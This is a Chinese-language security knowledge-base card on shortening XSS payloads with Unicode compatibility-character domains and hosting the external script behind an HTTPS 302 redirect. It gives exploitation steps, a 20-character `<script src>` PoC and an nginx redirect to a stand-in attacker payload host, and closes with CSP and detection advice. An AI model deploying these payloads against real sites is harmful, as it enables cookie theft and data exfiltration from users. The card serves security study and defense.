---
id: web-generic-xss-short-payload-idn-domain-https-redirect-hosting
title: 短 payload XSS 的外部 JS 托管：兼容字符缩短自有域名 + HTTPS 302 跳转，规避 DNS 重定向的证书不匹配
type: scenario
domain: web
path: web/generic/xss
technique: short-xss-external-js-idn-domain-https-redirect
tags:
- xss
- payload-construction
- idn
- unicode
- domain
- redirect
- tls
- length-limit
- hosting
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1234
  verified_at: '2026-12-14T08:32:59+08:00'
  notes: 已对照原文全文与全部5张图片核对：兼容字符分解（℡ U+2121 为 TEL、图03 实测 ˢʳ 写法归一化为 telsr.pw）、telsr.pw 注册价 1.28 美元、DNS 重定向证书不匹配 ABORT 与自建主机证书加 302 跳转流程均与原文一致；与既有最短 payload 卡为同一 payload 的不同后半段，非重复；原文未给组件版本，未设 affected_versions；无未验证点
url: /docs/web/generic/xss/web-generic-xss-short-payload-idn-domain-https-redirect-hosting/
draft: false
kb_aliases:
- 短域名 XSS 托管
- 兼容字符域名
- ℡ 域名
- XSS 外部脚本重定向
- DNS 重定向证书不匹配
- 短 payload 外部 JS 落地
---

## 一句话结论

当 XSS 因输入长度限制只能用 `<script src=//<短域>>` 加载外部脚本时，可用 Unicode 兼容字符把自有域名压进 20 字符内（℡→tel、㏛→sr、ﬀ→ff 等，浏览器按 IDNA/UTS46 归一化）；把该短域指向真正的 XSS 平台时，HTTPS 页面下不要用 DNS 层面的重定向——浏览器仍按短域校验证书，必然证书不匹配、脚本加载中止；正确做法是自建主机为短域配置有效证书，再用 HTTP 302 应用层重定向到恶意 JS 地址。

## 原理

- **长度受限时的外部脚本载荷**：`<script src=//host>` 只需 14 个字符的前缀，剩余长度全部留给域名；Unicode 兼容字符一个字符可表示 2~3 个 ASCII（℡ U+2121→tel、㏛ U+33DB→sr、ﬀ→ff、℠→sm、ﬆ→st、㎭→rad），浏览器解析主机名时做 IDNA/UTS46 兼容映射，因此 `//℡㏛.pw` 实际请求的是 `telsr.pw`。兼容字符域名注册便宜（原文 telsr.pw 约 1.28 美元/年），既缩短了 payload 又降低了成本。
- **短 payload 必须把真正逻辑外置**：`<svg/onload=alert(1)>` 之类只能弹框，实际利用（读 Cookie、回传数据）需要加载攻击者控制的远程 JS（XSSHunter 或自建平台），所以短域最终要指向该 JS。
- **HTTPS 下的证书约束**：协议相对 URL 在 HTTPS 页面会以 https 加载，TLS 校验的目标主机名是短域本身。DNS 重定向（CNAME/注册商域名转发到落地平台）只改变解析出的 IP，不改变 URL 主机名；浏览器向该 IP 索要“短域的证书”，得到的却是落地域名（如 xsshunter.com）的证书，主机名不匹配，连接中止，脚本加载失败（原文图 04 的 ABORT 流程）。
- **302 应用层重定向为什么可行**：第一跳仍是短域自己的服务器，它持有覆盖短域的有效证书，TLS 握手合法；服务器返回 `302 Location: https://落地域名/payload.js`，浏览器再与落地域名建立新的 TLS（证书匹配），随后加载恶意脚本。证书校验始终针对“当前连接的主机名”，两跳各自合法。
- **HTTP 页面无此问题**：明文 HTTP 不校验证书，DNS 重定向即可；但现代目标站点普遍 HTTPS，所以需要 302 方案。成本上主机最低约 1.44 美元/月，证书首年可免费（如 Let's Encrypt）。

## 触发条件

- XSS 注入点有严格长度限制（如 20 字符）且位于 HTML 上下文，只能容纳外部脚本载荷。
- 目标页面通过 HTTPS 加载（或可能被 HTTPS 包裹），外部脚本会走 TLS。
- CSP 未禁止短域脚本源（`script-src` 允许任意外部域）。
- 攻击者可注册/控制兼容字符短域，并能部署主机与有效证书。

## 利用步骤

1. 用兼容字符表拼出目标短域（如 tel+sr→℡㏛），注册 `telsr.pw` 这类廉价域名。
2. 构造长度达标 payload：`<script src=//℡㏛.pw>`（20 字符内，浏览器归一化为 telsr.pw）。
3. 为短域购买主机并签发覆盖该域名的有效证书；不要使用注册商的 DNS 转发/CNAME 指向落地平台。
4. 在短域服务器上配置 302 重定向到恶意 JS（如 XSSHunter 的 payload URL）。
5. 注入并触发 XSS：浏览器 → 短域 TLS（合法证书）→ 302 → 落地域 JS（合法证书）→ 脚本执行并回传数据。
6. 若目标为 HTTP，DNS 重定向也可用；若 CSP 拦截外域，改用内联短载荷（`<svg/onload=...>`）等其它载体。

## PoC

```text
# 20 字符内（℡→tel、㏛→sr，浏览器归一化为 telsr.pw）
<script src=//℡㏛.pw>
```

短域服务器 302 示意（原文通过主机面板的重定向功能实现，以下为等价配置）：

```nginx
server {
    listen 443 ssl;
    server_name telsr.pw;                       # 或以 xn-- 形式配置
    ssl_certificate     /path/fullchain.pem;    # 证书必须覆盖 telsr.pw
    ssl_certificate_key /path/privkey.pem;
    location / { return 302 https://xsshunter.example/payload.js; }
}
```

DNS 重定向（CNAME/域名转发到落地平台）在 HTTPS 下会因证书不匹配中止，不要使用。原文未给出具体服务器配置，上述 nginx 为等价示意，未实测。

## 变体与关联

- payload 本身的构造（斜杠分隔、省略闭合标签、IDN 兼容字符、varchar(20) 落库截断场景）见 [[web-generic-xss-shortest-payload-script-src-idn-domain]]；本卡聚焦外部 JS 的托管与 HTTPS 重定向这一后半段。
- 兼容字符可扩展：ﬀ→ff、℠→sm、ﬆ→st、㎭→rad、℡→tel、㏛→sr 等（Unicode 兼容分解）；原文正文用 ㏛（U+33DB→sr），图 03 的浏览器实测写法为 ˢʳ（U+02E2/U+02B3→s/r），两种写法都依赖兼容归一化，效果等价；选择时注意 IDNA 允许的码点与不同浏览器归一化的差异。
- 落地平台可换成自建 XSS 接收服务，302 目标相应改为自建 JS 地址。
- 边界：CSP `script-src` 白名单、短域被浏览器/网关拦截、证书配置失败或浏览器不做兼容归一化时失效。

## 检测与防御

- 防御：输出编码/白名单净化是根本；CSP `script-src` 白名单（禁止任意外部域）可同时阻断短域脚本与 302 跳转；对用户内容中的 `<script src>` 与协议相对 URL 做重点检测。
- 检测：页面/日志中出现含兼容字符（℡、㏛、ﬀ 等）或 punycode 的非常规外链域名；短域 302 跳转到与业务无关的 JS；同一短域被多个用户页面加载。
- 响应：封禁相关域名与跳转链、审查存储型 XSS 入口、启用 CSP 与输出编码。
